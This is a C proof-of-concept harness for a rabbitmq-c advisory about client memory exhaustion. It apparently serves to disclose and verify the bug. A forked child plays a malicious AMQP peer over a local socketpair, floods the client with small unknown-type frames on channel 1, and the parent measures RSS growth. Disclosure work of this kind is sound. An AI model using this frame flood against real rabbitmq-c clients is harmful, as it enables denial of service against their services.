/*
 * PoC harness for GHSA-5fp7-wg2f-hhgp
 * Remote client-side memory exhaustion in rabbitmq-c (<= 0.17.0)
 *
 * Fully local: a Unix socketpair() stands in for a malicious AMQP peer.
 * No broker and no network target are involved.
 *
 *   - channel_max is negotiated down to 1 on the client side.
 *   - The "peer" child writes `FRAMES` tiny (8-byte) raw frames with an
 *     unknown frame type (0xff) on channel 1.
 *   - The parent reads the stream with amqp_simple_wait_frame() and
 *     measures peak RSS before and after.
 *
 * On vulnerable source, each ignored unknown frame leaves a per-channel
 * pool page (~frame_max bytes) allocated, so RSS climbs even though every
 * frame is only 8 bytes. A build that validates channel_max / frame type
 * before amqp_get_or_create_channel_pool() rejects the first frame
 * (AMQP_STATUS_BAD_AMQP_DATA) and shows no growth.
 *
 * Build: see ../../docs/GHSA-5fp7-wg2f-hhgp.md
 *
 * Author: Yousif Wazni (yousif-IQ)
 * License: MIT
 */
#define _GNU_SOURCE
#include <rabbitmq-c/amqp.h>
#include <rabbitmq-c/tcp_socket.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/wait.h>

#ifndef FRAMES
#define FRAMES 262144u
#endif

/* AMQP frame wire layout: type(1) channel(2) size(4) payload(size) end(1 = 0xCE) */
#define UNKNOWN_FRAME_TYPE 0xff
#define TARGET_CHANNEL     1
#define PAYLOAD_LEN        8

static long peak_rss_kib(void) {
    FILE *f = fopen("/proc/self/status", "r");
    if (!f) return -1;
    char line[256];
    long kib = -1;
    while (fgets(line, sizeof line, f)) {
        if (strncmp(line, "VmHWM:", 6) == 0) {
            sscanf(line + 6, "%ld", &kib);
            break;
        }
    }
    fclose(f);
    return kib;
}

/* Write one raw AMQP frame with an attacker-chosen type. */
static int write_raw_frame(int fd, uint8_t type, uint16_t channel,
                           const uint8_t *payload, uint32_t len) {
    uint8_t hdr[7];
    hdr[0] = type;
    hdr[1] = (uint8_t)(channel >> 8);
    hdr[2] = (uint8_t)(channel & 0xff);
    hdr[3] = (uint8_t)(len >> 24);
    hdr[4] = (uint8_t)(len >> 16);
    hdr[5] = (uint8_t)(len >> 8);
    hdr[6] = (uint8_t)(len & 0xff);
    uint8_t end = 0xCE;
    if (write(fd, hdr, sizeof hdr) != (ssize_t)sizeof hdr) return -1;
    if (len && write(fd, payload, len) != (ssize_t)len) return -1;
    if (write(fd, &end, 1) != 1) return -1;
    return 0;
}

int main(void) {
    int sv[2];
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) {
        perror("socketpair");
        return 1;
    }

    pid_t pid = fork();
    if (pid < 0) {
        perror("fork");
        return 1;
    }

    if (pid == 0) {
        /* Child: the malicious peer. */
        close(sv[0]);
        uint8_t payload[PAYLOAD_LEN];
        memset(payload, 0x41, sizeof payload);
        for (unsigned i = 0; i < FRAMES; i++) {
            if (write_raw_frame(sv[1], UNKNOWN_FRAME_TYPE, TARGET_CHANNEL,
                                 payload, PAYLOAD_LEN) != 0) {
                _exit(2);
            }
        }
        shutdown(sv[1], SHUT_WR);
        close(sv[1]);
        _exit(0);
    }

    /* Parent: the rabbitmq-c client being attacked. */
    close(sv[1]);

    amqp_connection_state_t conn = amqp_new_connection();
    amqp_socket_t *sock = amqp_tcp_socket_new(conn);
    (void)sock;
    /* Attach the already-connected fd and pin channel_max=1, frame_max=131072. */
    amqp_set_sockfd(conn, sv[0]);
    amqp_tune_connection(conn, /*channel_max=*/1, /*frame_max=*/131072,
                         /*heartbeat=*/0);

    long rss_before = peak_rss_kib();

    amqp_frame_t frame;
    int wait_rc = 0;
    for (;;) {
        amqp_rpc_reply_t ok;
        (void)ok;
        wait_rc = amqp_simple_wait_frame(conn, &frame);
        if (wait_rc != AMQP_STATUS_OK) break;
        /* vulnerable source ignores unknown frames (frame_type == 0) */
    }

    long rss_after = peak_rss_kib();

    int status = 0;
    waitpid(pid, &status, 0);

    printf("channel=%d channel_max=1 frames=%u frame_bytes=%d "
           "wait_rc=%d rss_before_kib=%ld rss_after_kib=%ld\n",
           TARGET_CHANNEL, FRAMES, 7 + PAYLOAD_LEN + 1,
           wait_rc, rss_before, rss_after);
    printf("child_exit=%d result=%s\n",
           WIFEXITED(status) ? WEXITSTATUS(status) : -1,
           (rss_after > rss_before)
               ? "unknown frames were accepted and ignored while pages accumulated"
               : "no memory growth (patched / control build)");

    amqp_destroy_connection(conn);
    return 0;
}
